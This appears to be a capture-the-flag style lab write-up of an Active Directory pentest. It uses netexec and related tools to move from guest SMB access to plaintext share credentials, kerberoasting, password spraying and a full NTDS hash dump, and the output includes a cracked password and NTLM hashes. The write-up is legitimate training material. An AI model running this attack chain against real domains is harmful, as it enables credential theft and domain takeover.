---
title: "Martini-AD"
date: 2026-11-30 00:00:00 +0800
categories: [Hack Smarter Lab]
difficulty: easy
author: 0xmr
platform: Hack Smarter
image: /assets/img/posts/martiniAD-img-clean.png
---

## Objective
An adult beverage company "Martini Bars" recently had a corporate breach and the compliance and risk team dictates they perform a penetration test at one of their branch offices. The Hack Smarter team has been authorized to perform an internal black box pentest.

## Scope
```bash
Provided IP Address of Target. ==> $TARGET
It is a Black Box Pentest(no creds provided). 
```

### Recon
```bash
53/tcp    open  domain         <== DNS
88/tcp    open  kerberos-sec   <== Kerbros
135/tcp   open  msrpc          <== SMB
139/tcp   open  netbios-ssn    <== SMB
389/tcp   open  ldap           <== Ldap
445/tcp   open  microsoft-ds   <== SMB
464/tcp   open  kpasswd5     
593/tcp   open  http-rpc-epmap <== Rpc
636/tcp   open  ldapssl        <== Ldaps
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
3389/tcp  open  ms-wbt-server  <== RDP
5985/tcp  open  wsman          <== winrm
9389/tcp  open  adws           <== ADWS
```

# Access as mprice

Start look at the Anonymous Auth, netexec says we can do `(Null Auth:True)` in `DRY.MARTINI.BARS` Domain.

```bash
┌──(root💀0xmr)-[/lab-1]
└─# nxc smb 10.0.22.80 -u 'guest' -p ''
SMB         10.0.22.80      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True) SMB         10.0.22.80      445    DC01             [+] DRY.MARTINI.BARS\guest: 
```

we try multiple test to check if the domain accepts Null Auth or using thus patterns...
```bash
nxc smb $IP -u '' -p ''
nxc smb $IP -u 'guest' -p ''
nxc smb $IP -u 'doesnotexist' -p ''
```
after next look at the shares, we can read and write to `notes` share.
```

┌──(root💀0xmr)-[/lab-1]
└─# nxc smb 10.0.22.80 -u 'guest' -p '' --shares
SMB         10.0.22.80      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True) SMB         10.0.22.80      445    DC01             [+] DRY.MARTINI.BARS\guest: 
SMB         10.0.22.80      445    DC01             [*] Enumerated shares
SMB         10.0.22.80      445    DC01             Share           Permissions            Remark
SMB         10.0.22.80      445    DC01             -----           -----------            ------
SMB         10.0.22.80      445    DC01             ADMIN$                                 Remote Admin
SMB         10.0.22.80      445    DC01             C$                                     Default share
SMB         10.0.22.80      445    DC01             IPC$            READ                   Remote IPC
SMB         10.0.22.80      445    DC01             NETLOGON                               Logon server share 
SMB         10.0.22.80      445    DC01             notes           READ,WRITE    
```
Notes share contain few instruction or `mprice` valid creds their!
```bash
└─# cat notes.txt 
- Order more gin for lakeside
- Look for an engagement ring
- Check that notes works from Linux Mint

creds
mprice:*martini*

┌──(root💀0xmr)-[/lab-1]
└─# nxc smb 10.0.22.80 -u 'mprice' -p '*martini*'
SMB         10.0.22.80      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True) SMB         10.0.22.80      445    DC01             [+] DRY.MARTINI.BARS\mprice:*martini* 
```

# Access as athena.t0
After get the valid creds, i run the bloodhound collector to collect some loot. I use here a bash script that execute the multiple bloodhound collector like `souphound`,`rusthound`,`bloodyad` and `bloodhound-python`.
[source](https://github.com/0xmrsecurity/netBRS-ad)

```bash
┌──(root💀0xmr)-[/lab-1]
└─# bloodhound2enum                                                                                        
Enter Domain FQDN (dc.example.local):- DC01.DRY.MARTINI.BARS
Enter Domain Name (example.local):- DRY.MARTINI.BARS
Enter Domain IP Address:- 10.0.22.80
Put Valid Username :- mprice
Put valid Password for above user:- 
[*] BloodHound Enumeration script..
[*] Domain: DRY.MARTINI.BARS  FQDN: DC01.DRY.MARTINI.BARS  DC IP: 10.0.22.80  User: mprice
[*] Loot directory: bh_loot_20261201_031034_DRY.MARTINI.BARS
<snips>.....
```

### kerberoasting
```bash
┌──(root💀0xmr)-[/lab-1]
└─# nxc ldap 10.0.22.80 -u 'mprice' -p '*martini*' --kerberoasting output.txt
LDAP        10.0.22.80      389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:Enforced) (channel binding:No TLS cert) 
LDAP        10.0.22.80      389    DC01             [+] DRY.MARTINI.BARS\mprice:*martini* 
LDAP        10.0.22.80      389    DC01             [*] Skipping disabled account: krbtgt
LDAP        10.0.22.80      389    DC01             [*] Total of records returned 1
LDAP        10.0.22.80      389    DC01             [*] sAMAccountName: ATHENA_SVC, memberOf: ['CN=Remote Management Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS', 'CN=Remote Desktop Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS'], pwdLastSet: 2026-01-20 13:20:32.856622, lastLogon: <never>
LDAP        10.0.22.80      389    DC01             $krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTINI.BARS\ATHENA_SVC*$b2bcc1e8c471b9fb36bf55a7535377ed$f8b5bb724cd9454506799d62d85fa672f58551474c93d43bd83309860492562f87c17a564155d9ed5d1aaf8b973df57ef1ce12fdc677e134639dc3c6452ac7d75b2de0187423557ab5bba6d17aecfeec2b034a07f67589238fe31c6f4b083aa0df9742f6403b34fdc34a9ba9ef2af7e83ea3a8eeb5b9bb3fefc68844b9083ebc496d8a7d4970c7616bf470c35f541a0f21c54e8c7fdbf5e472cdfd5a5bfee70026b867fc086264228e2edb9b40877ea3230b464cefa9a1d985bf85dccc55a27234827995d0434c025691465a0a4b3831122f84b8f1365e3e81ffa149493cba711987d11bc6a90d5bfc30bbdfe6b042ee4f0b4f2549aec8f4e28b2b26b26fdef06ef1e60f36c15ad20b4cf16a4a786cc4ed80fb957c58d81e80061088917926d7d6066b1472b57f36c9a2f570edefc65d92078c13bb80bd7d309b08be55fd5404278fed12c042df45f77507a4ee6dd59dee17f6e88afff7a68b7c27d2f581a92b5b498e1e9469f248039c047b65d152679ebde62dcaf023aedb29b3aae94ec07bda33503876b70da4a5d3ec182a71df4a783d1230848512ad24e5e5c6d9405fd069c2f80a830a3650b65dc8aaf818382fa441763993e9a541e0dfae2c43bca76e68d02585530ced3688441f30597a4a9454dbf50a0b4f761834ddceba8f784939d8fd2fc9dd134981404dc291d1fa8e1ed0891bd2736169a7c06512abc07976ee07d9b2beb2dae750065eda217009800387a481b29588cd24ed50afb663bd93cd85b67879efc87cf9c1510e27e65d82624c4c49be37d8982c07ded2f5733fa7b2745ed0f521aaa736df9e6848c1ad9211c8747098a37a0fcf3981623dedb8f73dda17d704dfcfc48cc14a444b9094e7686108af5dc4ea605d836770b23320b96f1bba211603d63838b2c2c0d4db1e178b57dc4e9b022742e9c96e1a17186f881e288c7e31f94f44b7732e5f7d04d2012ae95a881dbdb823e6ffc26708c7bf4ade50f779790cb41055d314da355ed6fc80f603b8dece357433b3289470cde4588f6695bcd622963abd3cfd65387fdc65598ff72f1629a9dd552b96a7c55366f6d43259d8429d8da5a4336e4ae8bdccbdb0c0d561c1e35442a9867a741f5d9d9bbeacd2b2c4e455e4dc5253a1f7474dc2a851eec880846762e020ec5fb98d441343bb0cd5189798314a641b0fa057a9259db9f3ceb612394a852a3b55c3fa3eb99896fb3ac4a111222a61f329dea9c8299145253ecec84c5536891a3831c7673211e04e63ed22ca94fd31d4d9ceadc703f282e0632442455f32a69e7cec4baa4aadd5b0ebfa95c78686548b85e9e0589660e63c61cd23fed8e56c71fded7caf09fe371eb56414ef31f5229ebf914a499d7c9f58fbc42487d214ead354745991c822612a0a4e7cd6b988188b06702df98cff123cc6864f78277653e231dfaaa690704cae1c4bd60e4f18e79ade71e47f080e58b5d5cc9450aafe8dd4b4e6b0a261b115b8eb8633bdb19405a374594513be  
```

next i use the hascat to crack this hash,it crackable we recover the password from their.

# Access as ATHENA_SVC
### Password spray
After cracking the password, I sprayed that password across all the user accounts. I found that both **athena.t0** and **ATHENA_SVC** use the same password.This `athena.t0` user have administrative permission in the domain.

It is important to understand that even inside a company, people often reuse a single password for multiple accounts. This is very bad OPSEC and leads to these kinds of mistakes.

```bash
┌──(root💀kali)-[/home/kali/hacksmarter/Dec/lab-1]
└─# nxc smb 10.0.22.80 -u users.txt -p '1dirtymartini'  --continue-on-success             
SMB         10.0.22.80      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True  SMB         10.0.22.80      445    DC01             [-] DRY.MARTINI.BARS\Administrator:1dirtymartini STATUS_LOGON_FAILURE 
SMB         10.0.22.80      445    DC01             [-] DRY.MARTINI.BARS\Guest:1dirtymartini STATUS_LOGON_FAILURE 
SMB         10.0.22.80      445    DC01             [-] DRY.MARTINI.BARS\krbtgt:1dirtymartini STATUS_LOGON_FAILURE 
SMB         10.0.22.80      445    DC01             [-] DRY.MARTINI.BARS\mprice:1dirtymartini STATUS_LOGON_FAILURE 
SMB         10.0.22.80      445    DC01             [+] DRY.MARTINI.BARS\athena.t0:1dirtymartini (Pwn3d!)
SMB         10.0.22.80      445    DC01             [+] DRY.MARTINI.BARS\ATHENA_SVC:1dirtymartini
```

# ntds Dump
```bash
┌──(root💀0xmr)-[lab-1]
└─# nxc smb 10.1.40.60 -p '1dirtymartini' -u athena.t0 --ntds 
SMB         10.1.40.60      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True) SMB         10.1.40.60      445    DC01             [+] DRY.MARTINI.BARS\athena.t0:1dirtymartini (Pwn3d!)
SMB         10.1.40.60      445    DC01             [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB         10.1.40.60      445    DC01             Administrator:500:aad3b435b51404eeaad3b435b51404ee:d5cad8a9782b2879bf316f56936f1e36:::
SMB         10.1.40.60      445    DC01             Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
SMB         10.1.40.60      445    DC01             krbtgt:502:aad3b435b51404eeaad3b435b51404ee:22ebc290e67668629c8d0812662a9c51:::
SMB         10.1.40.60      445    DC01             DRY.MARTINI.BARS\mprice:1104:aad3b435b51404eeaad3b435b51404ee:821e97e217ddc6e433ac92e0b92955fc:::
SMB         10.1.40.60      445    DC01             DRY.MARTINI.BARS\athena.t0:1105:aad3b435b51404eeaad3b435b51404ee:5f4ae3ddff03f730dd0f1ab97f5849eb:::
SMB         10.1.40.60      445    DC01             DRY.MARTINI.BARS\ATHENA_SVC:1106:aad3b435b51404eeaad3b435b51404ee:5f4ae3ddff03f730dd0f1ab97f5849eb:::
SMB         10.1.40.60      445    DC01             DC01$:1000:aad3b435b51404eeaad3b435b51404ee:81bbbd9f3e9d32af54cf5bbb44387188:::
SMB         10.1.40.60      445    DC01             [+] Dumped 7 NTDS hashes to /root/.nxc/logs/ntds/DC01_10.1.40.60_2026-12-01_035146.ntds of which 6 were added to the database
```
